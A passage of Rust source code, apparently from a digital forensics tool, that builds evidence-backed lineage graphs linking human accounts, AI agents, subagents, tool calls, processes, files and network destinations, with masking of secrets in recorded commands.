//! Who did what through whom: the human account that prompted an agent,
//! the subagents it started, the tool calls each made, the processes the
//! operating system saw for them, and the destinations, files and cloud
//! resources those reached.
//!
//! Port of `.upstream/internal/lineage` (`lineage.go`, `render.go`).
//! Every edge is backed by something the evidence records — a parent id,
//! a tool_use id, a pid/ppid in telemetry, a path or destination named in
//! the recorded command, or a scored correlation. Time proximity alone is
//! never a basis.

use agentdfir_correlate::{assess_coverage, EndpointResult};
use agentdfir_detect::{mask_secrets, mask_truncate};
use agentdfir_endpoint::{Record, SourceHealth};
use agentdfir_schema::{Event, Finding};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeMap, HashMap, HashSet};

pub const SCHEMA: &str = "agentdfir.lineage/1";
pub const SPEC_REVISION: &str = "0.2.2";

// Node kinds.
pub const KIND_HUMAN: &str = "human";
pub const KIND_AGENT: &str = "agent";
pub const KIND_SUBAGENT: &str = "subagent";
pub const KIND_TOOL_CALL: &str = "tool_call";
pub const KIND_PROCESS: &str = "process";
pub const KIND_NETWORK: &str = "network";
pub const KIND_FILE: &str = "file";
pub const KIND_CLOUD: &str = "cloud_resource";
pub const KIND_MCP: &str = "mcp_server";
pub const KIND_OUTCOME: &str = "outcome";

// Edge assurance.
pub const ASSURANCE_VERIFIED: &str = "verified";
pub const ASSURANCE_CORROBORATED: &str = "corroborated";
pub const ASSURANCE_INFERRED: &str = "inferred";

// Edge bases.
pub const BASIS_HUMAN_PROMPT: &str = "human prompt recorded in this agent's transcript";
pub const BASIS_SPAWN_MATCH: &str =
    "tool_use_id match: the spawn tool call and its launch record name this agent";
pub const BASIS_SPAWN_RECORD: &str =
    "spawn record names this agent (the spawning tool call is not in the evidence)";
pub const BASIS_PARENT_ID: &str = "recorded parent id";
pub const BASIS_AGENT_ID: &str = "recorded agent id on the tool call";
pub const BASIS_NAMED_DEST: &str = "destination named in the recorded command";
pub const BASIS_NAMED_FILE: &str = "file path in the recorded tool input";
pub const BASIS_NAMED_MCP: &str = "MCP server named in the recorded tool name";
pub const BASIS_ENDPOINT_PID: &str = "endpoint pid";
pub const BASIS_ENDPOINT_PPID: &str = "endpoint ppid";
pub const BASIS_CORRELATED: &str = "correlated";
pub const BASIS_OUTCOME_RECORD: &str = "telemetry record of the effect";
pub const BASIS_OUTCOME_WITNESS: &str = "host witness read the file at acquisition";

const MAX_REFS: usize = 5;
const DEFAULT_MAX_NODES: usize = 20_000;
const DEFAULT_MAX_EDGES: usize = 50_000;

/// Resolved AI login behind a transcript.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Account {
    pub key: String,
    pub label: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub email: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub org: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub source: String,
    #[serde(default)]
    pub known: bool,
}

/// Resolves the AI login a transcript ran under. `None` means accounts
/// are not resolved and the human node names the profile only.
pub type AccountFunc = Box<dyn Fn(&str, &str) -> Option<Account> + Send + Sync>;

#[derive(Default)]
pub struct Input {
    pub case_id: String,
    pub events: Vec<Event>,
    pub findings: Vec<Finding>,
    pub correlation: Option<EndpointResult>,
    pub account: Option<AccountFunc>,
}

impl std::fmt::Debug for Input {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("Input")
            .field("case_id", &self.case_id)
            .field("events", &self.events.len())
            .field("findings", &self.findings.len())
            .field("correlation", &self.correlation.is_some())
            .field("account", &self.account.is_some())
            .finish()
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Options {
    pub session_id: String,
    pub finding: String,
    pub max_nodes: usize,
    pub max_edges: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Graph {
    pub schema: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub spec: String,
    pub case_id: String,
    pub scope: Scope,
    #[serde(default)]
    pub nodes: Vec<Node>,
    #[serde(default)]
    pub edges: Vec<Edge>,
    pub limits: Limits,
    #[serde(default)]
    pub truncated: bool,
    #[serde(default)]
    pub omitted: Omitted,
    #[serde(default)]
    pub notes: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Scope {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub session_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub finding: String,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub findings: Vec<String>,
    #[serde(default)]
    pub events: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Limits {
    pub max_nodes: usize,
    pub max_edges: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Omitted {
    #[serde(default)]
    pub nodes: usize,
    #[serde(default)]
    pub edges: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Node {
    pub id: String,
    pub kind: String,
    pub label: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub state: String,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub attrs: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub refs: Vec<Ref>,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct Edge {
    pub from: String,
    pub to: String,
    pub relation: String,
    pub basis: String,
    pub state: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub confidence: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub note: String,
    #[serde(default)]
    pub refs: Vec<Ref>,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub limitations: Vec<String>,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub assurance: String,
    /// Coverage limitations, appended in `finish` (not serialized).
    #[serde(skip)]
    pub coverage: Vec<String>,
}

#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Ref {
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub artifact_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub path: String,
    #[serde(default, skip_serializing_if = "is_zero")]
    pub line: i64,
    #[serde(default, skip_serializing_if = "is_zero")]
    pub offset: i64,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub event_id: String,
    #[serde(default, skip_serializing_if = "String::is_empty")]
    pub external: String,
}

fn is_zero(v: &i64) -> bool {
    *v == 0
}

impl Ref {
    /// Render a reference for a human.
    pub fn to_human(&self) -> String {
        if !self.external.is_empty() {
            return format!("telemetry {}", self.external);
        }
        let id: String = self.artifact_id.chars().take(12).collect();
        format!(
            "{}:{} (artifact {}, offset {})",
            self.path, self.line, id, self.offset
        )
    }
}

impl std::fmt::Display for Ref {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.to_human())
    }
}

// Backwards-compatible aliases for the original stub types.
pub type LineageGraph = Graph;
pub type LineageNode = Node;
pub type LineageEdge = Edge;

/// Build a human -> agent -> tool -> process -> destination graph.
pub fn build_lineage(agent: &str, tool: &str, destination: &str) -> Graph {
    let mut g = Graph {
        schema: SCHEMA.into(),
        case_id: String::new(),
        ..Default::default()
    };
    let mk = |id: &str, kind: &str, label: &str| Node {
        id: id.into(),
        kind: kind.into(),
        label: label.into(),
        ..Default::default()
    };
    g.nodes = vec![
        mk("human", KIND_HUMAN, "human"),
        mk("agent", KIND_AGENT, agent),
        mk("tool", KIND_TOOL_CALL, tool),
        mk("destination", KIND_NETWORK, destination),
    ];
    g.edges = vec![
        Edge {
            from: "human".into(),
            to: "agent".into(),
            relation: "prompted".into(),
            basis: BASIS_HUMAN_PROMPT.into(),
            ..Default::default()
        },
        Edge {
            from: "agent".into(),
            to: "tool".into(),
            relation: "invoked".into(),
            basis: BASIS_AGENT_ID.into(),
            ..Default::default()
        },
        Edge {
            from: "tool".into(),
            to: "destination".into(),
            relation: "named_destination".into(),
            basis: BASIS_NAMED_DEST.into(),
            ..Default::default()
        },
    ];
    g
}

// ---------------------------------------------------------------------------
// Time helpers (RFC 3339)
// ---------------------------------------------------------------------------

/// Parse an RFC 3339 timestamp into (epoch seconds, nanoseconds).
pub fn parse_rfc3339(s: &str) -> Option<(i64, u32)> {
    let (date, rest) = s.split_once('T').or_else(|| s.split_once(' '))?;
    let mut dp = date.split('-');
    let y: i64 = dp.next()?.parse().ok()?;
    let mo: u32 = dp.next()?.parse().ok()?;
    let d: u32 = dp.next()?.parse().ok()?;
    if dp.next().is_some() {
        return None;
    }
    let (time, off) = if let Some(t) = rest.strip_suffix('Z') {
        (t, 0i64)
    } else {
        let idx = rest.rfind(['+', '-'])?;
        if idx == 0 {
            return None;
        }
        let (t, o) = rest.split_at(idx);
        let (oh, om) = o[1..].split_once(':')?;
        let sign: i64 = if o.starts_with('-') { -1 } else { 1 };
        let off = sign * (oh.parse::<i64>().ok()? * 3600 + om.parse::<i64>().ok()? * 60);
        (t, off)
    };
    let (hms, frac) = match time.split_once('.') {
        Some((a, b)) => (a, Some(b)),
        None => (time, None),
    };
    let mut tp = hms.split(':');
    let hh: i64 = tp.next()?.parse().ok()?;
    let mm: i64 = tp.next()?.parse().ok()?;
    let ss: i64 = tp.next()?.parse().ok()?;
    if tp.next().is_some() {
        return None;
    }
    let mut nanos: u32 = 0;
    if let Some(f) = frac {
        if f.is_empty() || !f.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        let mut digits = f.to_string();
        digits.truncate(9);
        while digits.len() < 9 {
            digits.push('0');
        }
        nanos = digits.parse().ok()?;
    }
    let days = days_from_civil(y, mo as i64, d as i64);
    Some((days * 86_400 + hh * 3600 + mm * 60 + ss - off, nanos))
}

fn days_from_civil(y: i64, m: i64, d: i64) -> i64 {
    let y_adj = if m <= 2 { y - 1 } else { y };
    let era = if y_adj >= 0 { y_adj } else { y_adj - 399 } / 400;
    let yoe = y_adj - era * 400;
    let mp = (m + 9) % 12;
    let doy = (153 * mp + 2) / 5 + d - 1;
    let doe = yoe * 365 + yoe / 4 - yoe / 100 + doy;
    era * 146_097 + doe - 719_468
}

fn civil_from_days(z: i64) -> (i64, u32, u32) {
    let z = z + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = z - era * 146_097;
    let yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    let y = yoe + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = (doy - (153 * mp + 2) / 5 + 1) as u32;
    let m = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if m <= 2 { y + 1 } else { y }, m, d)
}

/// Format epoch seconds as RFC 3339 UTC (seconds precision).
pub fn format_rfc3339(secs: i64) -> String {
    let days = secs.div_euclid(86_400);
    let rem = secs.rem_euclid(86_400);
    let (y, m, d) = civil_from_days(days);
    format!(
        "{:04}-{:02}-{:02}T{:02}:{:02}:{:02}Z",
        y,
        m,
        d,
        rem / 3600,
        (rem % 3600) / 60,
        rem % 60
    )
}

/// Format epoch seconds + nanos as RFC 3339 with a trimmed fraction.
pub fn format_rfc3339_nano(secs: i64, nanos: u32) -> String {
    let base = format_rfc3339(secs);
    if nanos == 0 {
        return base;
    }
    let mut frac = format!("{:09}", nanos);
    while frac.ends_with('0') {
        frac.pop();
    }
    format!("{}Z", &base[..base.len() - 1]).replace("Z", &format!(".{frac}Z"))
}

pub fn duration_str(ms: i64) -> String {
    if ms % 1000 == 0 {
        format!("{}s", ms / 1000)
    } else if ms % 100 == 0 {
        format!("{}.{}s", ms / 1000, (ms % 1000) / 100)
    } else {
        format!("{ms}ms")
    }
}

fn signed_ms(ms: i64) -> String {
    if ms < 0 {
        format!("-{}", duration_str(-ms))
    } else {
        format!("+{}", duration_str(ms))
    }
}

// ---------------------------------------------------------------------------
// Field accessors for schema::Event (all Option<String> in Rust)
// ---------------------------------------------------------------------------

fn s(o: &Option<String>) -> &str {
    o.as_deref().unwrap_or("")
}
fn ev_id(e: &Event) -> &str {
    &e.event_id
}
fn ev_type(e: &Event) -> &str {
    &e.event_type
}
fn ev_ts(e: &Event) -> &str {
    s(&e.timestamp)
}
fn ev_host(e: &Event) -> &str {
    s(&e.host)
}
fn ev_session(e: &Event) -> &str {
    s(&e.session_id)
}
fn ev_agent(e: &Event) -> &str {
    s(&e.agent_id)
}
fn ev_parent(e: &Event) -> &str {
    s(&e.parent_agent_id)
}
fn ev_tool(e: &Event) -> &str {
    s(&e.tool)
}
fn ev_tool_call_id(e: &Event) -> &str {
    s(&e.tool_call_id)
}
fn ev_command(e: &Event) -> &str {
    s(&e.command)
}
fn ev_file(e: &Event) -> &str {
    s(&e.file)
}
fn ev_netdest(e: &Event) -> &str {
    s(&e.network_destination)
}
fn ev_action(e: &Event) -> &str {
    s(&e.action)
}
fn ev_mcp(e: &Event) -> &str {
    s(&e.mcp_server)
}
fn ev_product(e: &Event) -> &str {
    s(&e.product)
}
fn ev_witness(e: &Event) -> &str {
    s(&e.witness_note)
}
fn ev_task(e: &Event) -> &str {
    s(&e.task_id)
}
fn ev_state(e: &Event) -> &str {
    &e.corroboration_state
}
fn ev_path(e: &Event) -> &str {
    s(&e.source_logical_path)
}

fn event_ref(e: &Event) -> Ref {
    Ref {
        artifact_id: e.source_artifact.clone(),
        path: ev_path(e).to_string(),
        line: e.source_line,
        offset: e.source_offset,
        event_id: ev_id(e).to_string(),
        ..Default::default()
    }
}

fn agent_id(id: &str) -> String {
    format!("agent:{id}")
}
fn tool_id(e: &Event) -> String {
    format!("tool:{}", e.event_id)
}

fn finding_key(rule_id: &str, evidence: &[String]) -> String {
    let first = evidence.first().map(String::as_str).unwrap_or("");
    format!("finding:{rule_id}|{first}")
}

fn account_key(logical: &str, product: &str) -> String {
    let p = logical.strip_prefix('/').unwrap_or(logical);
    if let Some(i) = p.find("local-agent-mode-sessions/") {
        let rest = &p[i + "local-agent-mode-sessions/".len()..];
        if let Some(j) = rest.find('/') {
            if j > 0 {
                return format!("cowork:{}", &rest[..j]);
            }
        }
    }
    let seg = p.split('/').next().unwrap_or(p);
    if seg.starts_with('.') && seg != "." && seg != ".." {
        if seg == ".claude.json" {
            return ".claude".to_string();
        }
        return seg.to_string();
    }
    if !product.is_empty() {
        return product.to_string();
    }
    "unknown".to_string()
}

fn product_name(p: &str) -> &str {
    match p {
        "claude-code" => "Claude Code",
        "claude-cowork" => "Claude desktop",
        "codex-cli" => "Codex",
        "codex-app" => "Codex app",
        "gemini-cli" => "Gemini CLI",
        "cursor" => "Cursor",
        "copilot-cli" => "Copilot CLI",
        "copilot-chat" => "Copilot Chat",
        "cline" => "Cline",
        "roo" => "Roo",
        "openclaw" => "OpenClaw",
        "opencode" => "OpenCode",
        "aider" => "Aider",
        "warp" => "Warp",
        _ => p,
    }
}

fn base_name(p: &str) -> String {
    match p.rfind(['/', '\\']) {
        Some(i) => p[i + 1..].to_string(),
        None => p.to_string(),
    }
}

fn dest_of(r: &Record) -> String {
    if !r.dest_host.is_empty() {
        r.dest_host.to_ascii_lowercase()
    } else {
        r.dest_ip.to_ascii_lowercase()
    }
}

fn non_empty(m: BTreeMap<String, String>) -> BTreeMap<String, String> {
    m.into_iter().filter(|(_, v)| !v.is_empty()).collect()
}

fn sorted_keys<V>(m: &HashMap<String, V>) -> Vec<String> {
    let mut out: Vec<String> = m.keys().cloned().collect();
    out.sort();
    out
}

// ---------------------------------------------------------------------------
// Build
// ---------------------------------------------------------------------------

struct Builder {
    input: Input,
    opts: Options,
    graph: Graph,
    nodes: HashMap<String, Node>,
    edges: HashMap<String, Edge>,
    sel: Vec<usize>,
    seeds: HashSet<String>,
}

pub fn build(input: Input, opts: Options) -> Result<Graph, String> {
    let mut o = opts;
    if o.max_nodes == 0 {
        o.max_nodes = DEFAULT_MAX_NODES;
    }
    if o.max_edges == 0 {
        o.max_edges = DEFAULT_MAX_EDGES;
    }
    let mut b = Builder {
        input,
        opts: o,
        graph: Graph {
            schema: SCHEMA.into(),
            spec: SPEC_REVISION.into(),
            case_id: String::new(),
            ..Default::default()
        },
        nodes: HashMap::new(),
        edges: HashMap::new(),
        sel: Vec::new(),
        seeds: HashSet::new(),
    };
    b.graph.case_id = b.input.case_id.clone();
    b.graph.limits = Limits {
        max_nodes: b.opts.max_nodes,
        max_edges: b.opts.max_edges,
    };
    b.graph.scope.session_id = b.opts.session_id.clone();
    b.graph.scope.finding = b.opts.finding.clone();
    b.scope()?;
    b.build_graph();
    b.finish();
    Ok(b.graph)
}

/// Go-named alias for [`build`].
#[allow(non_snake_case)]
pub fn Build(input: Input, opts: Options) -> Result<Graph, String> {
    build(input, opts)
}

impl Builder {
    fn scope(&mut self) -> Result<(), String> {
        let ev = &self.input.events;
        if self.opts.finding.is_empty() {
            for (i, e) in ev.iter().enumerate() {
                if self.opts.session_id.is_empty() || ev_session(e) == self.opts.session_id {
                    self.sel.push(i);
                }
            }
            if !self.opts.session_id.is_empty() && self.sel.is_empty() {
                return Err(format!("no events for session {:?}", self.opts.session_id));
            }
            self.graph.scope.events = self.sel.len();
            return Ok(());
        }
        let fs = select_findings(&self.input.findings, &self.opts.finding);
        if fs.is_empty() {
            return Err(format!(
                "no finding matches {:?} (use its index in findings.json, its key finding:RULE|ref, or a rule id)",
                self.opts.finding
            ));
        }
        let mut by_id: HashMap<String, usize> = HashMap::new();
        for (i, e) in ev.iter().enumerate() {
            by_id.insert(e.event_id.clone(), i);
        }
        let ref_idx = ref_index(ev);
        let mut cited: HashSet<usize> = HashSet::new();
        for f in &fs {
            self.graph
                .scope
                .findings
                .push(finding_key(&f.rule_id, &f.evidence_refs));
            for st in &f.chain_steps {
                if let Some(&i) = by_id.get(&st.event_id) {
                    cited.insert(i);
                }
            }
            for r in &f.evidence_refs {
                if let Some(id) = event_for_ref(&ref_idx, r) {
                    if let Some(&i) = by_id.get(&id) {
                        cited.insert(i);
                    }
                }
            }
        }
        if cited.is_empty() {
            self.graph.notes.push(
                "the finding cites no transcript event (a configuration or artifact finding); the graph is empty"
                    .into(),
            );
        }
        let parent = spawn_parents(ev);
        let mut agents: HashSet<String> = HashSet::new();
        for &i in &cited {
            let mut a = ev_agent(&ev[i]).to_string();
            for _ in 0..64 {
                if a.is_empty() || !agents.insert(a.clone()) {
                    break;
                }
                a = parent.get(&a).cloned().unwrap_or_default();
            }
        }
        let mut first_prompt: HashSet<String> = HashSet::new();
        for (i, e) in ev.iter().enumerate() {
            let mut take = cited.contains(&i);
            match ev_type(e) {
                t if t == agentdfir_schema::EVENT_AGENT_SPAWN
                    && agents.contains(ev_task(e))
                    && agents.contains(ev_agent(e)) =>
                {
                    take = true;
                }
                _ if !ev_parent(e).is_empty()
                    && agents.contains(ev_agent(e))
                    && agents.contains(ev_parent(e))
                    && !first_prompt.contains(&format!("p:{}", ev_agent(e))) =>
                {
                    first_prompt.insert(format!("p:{}", ev_agent(e)));
                    take = true;
                }
                t if t == agentdfir_schema::EVENT_HUMAN_PROMPT
                    && agents.contains(ev_agent(e))
                    && !first_prompt.contains(ev_agent(e)) =>
                {
                    first_prompt.insert(ev_agent(e).to_string());
                    take = true;
                }
                _ => {}
            }
            if take {
                self.sel.push(i);
            }
            if cited.contains(&i) {
                if ev_type(e) == agentdfir_schema::EVENT_TOOL_CALL {
                    self.seeds.insert(tool_id(e));
                } else if !ev_agent(e).is_empty() {
                    self.seeds.insert(agent_id(ev_agent(e)));
                }
            }
        }
        self.graph.scope.events = self.sel.len();
        Ok(())
    }

    fn node(&mut self, n: Node) -> Option<()> {
        if self.nodes.contains_key(&n.id) {
            return Some(());
        }
        if self.nodes.len() >= self.opts.max_nodes {
            self.graph.omitted.nodes += 1;
            return None;
        }
        self.nodes.insert(n.id.clone(), n);
        Some(())
    }

    fn edge(&mut self, e: Edge) {
        if !self.nodes.contains_key(&e.from) || !self.nodes.contains_key(&e.to) {
            self.graph.omitted.edges += 1;
            return;
        }
        let key = format!("{}\0{}\0{}", e.from, e.to, e.relation);
        if let Some(ex) = self.edges.get_mut(&key) {
            for r in e.refs {
                if ex.refs.len() < MAX_REFS {
                    ex.refs.push(r);
                }
            }
            return;
        }
        if self.edges.len() >= self.opts.max_edges {
            self.graph.omitted.edges += 1;
            return;
        }
        self.edges.insert(key, e);
    }

    fn build_graph(&mut self) {
        let ev = self.input.events.clone();
        let mut by_id: HashMap<String, usize> = HashMap::new();
        let mut call_agent: HashMap<String, String> = HashMap::new();
        for &i in &self.sel {
            by_id.insert(ev[i].event_id.clone(), i);
            if ev_type(&ev[i]) == agentdfir_schema::EVENT_TOOL_CALL
                && !ev_tool_call_id(&ev[i]).is_empty()
            {
                call_agent.insert(
                    ev_tool_call_id(&ev[i]).to_string(),
                    ev_agent(&ev[i]).to_string(),
                );
            }
        }
        let mut orphans: HashSet<String> = HashSet::new();
        for f in &self.input.findings {
            if f.rule_id == "ORPHAN_AGENT" && !f.agent_id.as_deref().unwrap_or("").is_empty() {
                orphans.insert(f.agent_id.clone().unwrap_or_default());
            }
        }
        let mut matches: HashMap<String, Vec<agentdfir_correlate::Match>> = HashMap::new();
        if let Some(c) = &self.input.correlation {
            for m in &c.matches {
                matches
                    .entry(m.event_id.clone())
                    .or_default()
                    .push(m.clone());
            }
            if c.matches_omitted > 0 {
                self.graph.notes.push(format!(
                    "{} correlation pairing(s) were not kept by the correlation stage (bound); their process edges are missing",
                    c.matches_omitted
                ));
            }
        }
        let mut first_prompt: HashMap<String, Event> = HashMap::new();
        let mut prompts: HashMap<String, usize> = HashMap::new();
        let sel = self.sel.clone();
        for &i in &sel {
            let e = ev[i].clone();
            if !ev_agent(&e).is_empty() {
                self.agent_node(&e, ev_agent(&e), &orphans);
            }
            match ev_type(&e) {
                t if t == agentdfir_schema::EVENT_HUMAN_PROMPT => {
                    first_prompt
                        .entry(ev_agent(&e).to_string())
                        .or_insert_with(|| e.clone());
                    *prompts.entry(ev_agent(&e).to_string()).or_insert(0) += 1;
                }
                t if t == agentdfir_schema::EVENT_AGENT_SPAWN => {
                    if ev_task(&e).is_empty() || ev_task(&e) == ev_agent(&e) {
                        continue;
                    }
                    self.agent_node(&e, ev_task(&e), &orphans);
                    let basis = if !ev_tool_call_id(&e).is_empty()
                        && call_agent.get(ev_tool_call_id(&e)).map(String::as_str)
                            == Some(ev_agent(&e))
                    {
                        BASIS_SPAWN_MATCH
                    } else {
                        BASIS_SPAWN_RECORD
                    };
                    let note = if !ev_tool_call_id(&e).is_empty() {
                        format!("tool_use_id {}", ev_tool_call_id(&e))
                    } else {
                        String::new()
                    };
                    self.edge(Edge {
                        from: agent_id(ev_agent(&e)),
                        to: agent_id(ev_task(&e)),
                        relation: "spawned".into(),
                        basis: basis.into(),
                        state: ev_state(&e).to_string(),
                        note,
                        refs: vec![event_ref(&e)],
                        ..Default::default()
                    });
                }
                t if t == agentdfir_schema::EVENT_TOOL_CALL => {
                    let ms = matches.get(&e.event_id).cloned().unwrap_or_default();
                    self.tool_call(&e, &ms);
                }
                _ => {}
            }
            if !ev_parent(&e).is_empty()
                && ev_parent(&e) != "UNKNOWN"
                && ev_parent(&e) != ev_agent(&e)
                && !ev_agent(&e).is_empty()
            {
                if !self.nodes.contains_key(&agent_id(ev_parent(&e))) {
                    self.node(Node {
                        id: agent_id(ev_parent(&e)),
                        kind: KIND_AGENT.into(),
                        label: ev_parent(&e).to_string(),
                        attrs: [(
                            "note".to_string(),
                            "named as parent; no records of its own in scope".to_string(),
                        )]
                        .into_iter()
                        .collect(),
                        ..Default::default()
                    });
                }
                self.edge(Edge {
                    from: agent_id(ev_parent(&e)),
                    to: agent_id(ev_agent(&e)),
                    relation: "spawned".into(),
                    basis: BASIS_PARENT_ID.into(),
                    state: ev_state(&e).to_string(),
                    refs: vec![event_ref(&e)],
                    ..Default::default()
                });
            }
        }
        // Human -> agent, for agents whose transcript records a human prompt.
        for id in sorted_keys(&first_prompt) {
            let e = first_prompt[&id].clone();
            let (hid, label, attrs, acct_basis) = self.human(&e);
            self.node(Node {
                id: hid.clone(),
                kind: KIND_HUMAN.into(),
                label,
                attrs,
                ..Default::default()
            });
            self.edge(Edge {
                from: hid,
                to: agent_id(&id),
                relation: "prompted".into(),
                basis: format!("{BASIS_HUMAN_PROMPT}; {acct_basis}"),
                state: ev_state(&e).to_string(),
                note: format!(
                    "{} human prompt(s) in scope",
                    prompts.get(&id).copied().unwrap_or(0)
                ),
                refs: vec![event_ref(&e)],
                ..Default::default()
            });
        }
        let mut quiet = 0usize;
        for id in sorted_keys(&self.nodes) {
            let (kind, label) = match self.nodes.get(&id) {
                Some(n) => (n.kind.clone(), n.label.clone()),
                None => continue,
            };
            if kind != KIND_AGENT || !label.starts_with("main:") {
                continue;
            }
            if first_prompt.contains_key(&label) {
                continue;
            }
            quiet += 1;
            if quiet <= 25 {
                self.graph.notes.push(format!(
                    "agent {label}: no human prompt in scope (headless launch, a prompt delivered another way, or not collected)"
                ));
            }
        }
        if quiet > 25 {
            self.graph.notes.push(format!(
                "{} more agent(s) with no human prompt in scope",
                quiet - 25
            ));
        }
    }

    fn agent_node(&mut self, e: &Event, id: &str, orphans: &HashSet<String>) {
        let kind = if id.starts_with("main:") && !spawn_parents(&self.input.events).contains_key(id)
        {
            KIND_AGENT
        } else {
            KIND_SUBAGENT
        };
        let mut attrs = BTreeMap::new();
        if !ev_session(e).is_empty() {
            attrs.insert("session_id".into(), ev_session(e).to_string());
        }
        if !ev_product(e).is_empty() {
            attrs.insert("product".into(), ev_product(e).to_string());
        }
        if orphans.contains(id) {
            attrs.insert("parent".into(), "UNKNOWN".into());
        }
        self.node(Node {
            id: agent_id(id),
            kind: kind.into(),
            label: id.to_string(),
            attrs,
            ..Default::default()
        });
    }

    fn human(&self, e: &Event) -> (String, String, BTreeMap<String, String>, String) {
        let key = account_key(ev_path(e), ev_product(e));
        let mut attrs = BTreeMap::new();
        attrs.insert("profile".into(), key.clone());
        let mut label = format!(
            "{} · profile {key} (login not recorded)",
            product_name(ev_product(e))
        );
        let mut basis =
            format!("transcript stored under profile {key}; no login file for it in the case");
        if let Some(acct) = self
            .input
            .account
            .as_ref()
            .and_then(|f| f(ev_path(e), ev_product(e)))
        {
            let k = acct.key.clone();
            attrs.insert("profile".into(), k.clone());
            label = acct.label.clone();
            if !acct.email.is_empty() {
                attrs.insert("email".into(), acct.email.clone());
            }
            if !acct.org.is_empty() {
                attrs.insert("org".into(), acct.org.clone());
            }
            if !acct.source.is_empty() {
                attrs.insert("login_source".into(), acct.source.clone());
            }
            if acct.known && !acct.source.is_empty() {
                basis = format!(
                    "transcript stored under profile {}, whose login file {} names this account",
                    acct.key, acct.source
                );
            }
        }
        (format!("human:{key}"), label, attrs, basis)
    }

    fn tool_call(&mut self, e: &Event, ms: &[agentdfir_correlate::Match]) {
        let mut attrs = BTreeMap::new();
        let put = |attrs: &mut BTreeMap<String, String>, k: &str, v: &str| {
            if !v.is_empty() {
                attrs.insert(k.to_string(), v.to_string());
            }
        };
        put(&mut attrs, "tool", ev_tool(e));
        put(&mut attrs, "tool_call_id", ev_tool_call_id(e));
        put(&mut attrs, "timestamp", ev_ts(e));
        put(&mut attrs, "session_id", ev_session(e));
        let full = e.full_command();
        put(&mut attrs, "command", &mask_truncate(full, 200));
        put(&mut attrs, "file", &mask_secrets(ev_file(e)));
        put(&mut attrs, "action", ev_action(e));
        put(&mut attrs, "witness_note", &mask_secrets(ev_witness(e)));
        let mut label = ev_tool(e).to_string();
        if !full.is_empty() {
            label.push_str(": ");
            label.push_str(&mask_truncate(full, 60));
        } else if !ev_file(e).is_empty() {
            label.push_str(": ");
            label.push_str(&mask_truncate(ev_file(e), 60));
        }
        let tid = tool_id(e);
        if self
            .node(Node {
                id: tid.clone(),
                kind: KIND_TOOL_CALL.into(),
                label,
                state: ev_state(e).to_string(),
                attrs,
                refs: vec![event_ref(e)],
            })
            .is_none()
        {
            return;
        }
        let ref_ = vec![event_ref(e)];
        let needs = if !ev_command(e).is_empty() {
            "process"
        } else if !ev_netdest(e).is_empty() {
            "network"
        } else if !ev_file(e).is_empty() {
            "file"
        } else {
            ""
        };
        if !ev_agent(e).is_empty() {
            self.edge(Edge {
                from: agent_id(ev_agent(e)),
                to: tid.clone(),
                relation: "invoked".into(),
                basis: BASIS_AGENT_ID.into(),
                state: ev_state(e).to_string(),
                refs: ref_.clone(),
                coverage: self.coverage(e, needs),
                ..Default::default()
            });
        }
        let mut dests = agentdfir_netdest::extract(full);
        if !ev_netdest(e).is_empty() && !dests.contains(&ev_netdest(e).to_string()) {
            dests.insert(0, ev_netdest(e).to_string());
        }
        for (k, d) in dests.iter().enumerate() {
            if k >= MAX_REFS {
                break;
            }
            let h = agentdfir_netdest::host(d).to_ascii_lowercase();
            if self
                .node(Node {
                    id: format!("network:{h}"),
                    kind: KIND_NETWORK.into(),
                    label: h.clone(),
                    ..Default::default()
                })
                .is_some()
            {
                self.edge(Edge {
                    from: tid.clone(),
                    to: format!("network:{h}"),
                    relation: "named_destination".into(),
                    basis: BASIS_NAMED_DEST.into(),
                    state: ev_state(e).to_string(),
                    note: "the command names it; a connection is shown only by a telemetry edge"
                        .into(),
                    refs: ref_.clone(),
                    coverage: self.coverage(e, "network"),
                    ..Default::default()
                });
            }
        }
        if !ev_file(e).is_empty() {
            let rel = match ev_action(e) {
                "write_file" => "wrote",
                "edit_file" => "edited",
                "read_file" => "read",
                _ => "named_file",
            };
            let mut basis = BASIS_NAMED_FILE.to_string();
            if ev_witness(e).contains("host witness:") {
                basis.push_str("; ");
                basis.push_str(&mask_secrets(ev_witness(e)));
            }
            if self
                .node(Node {
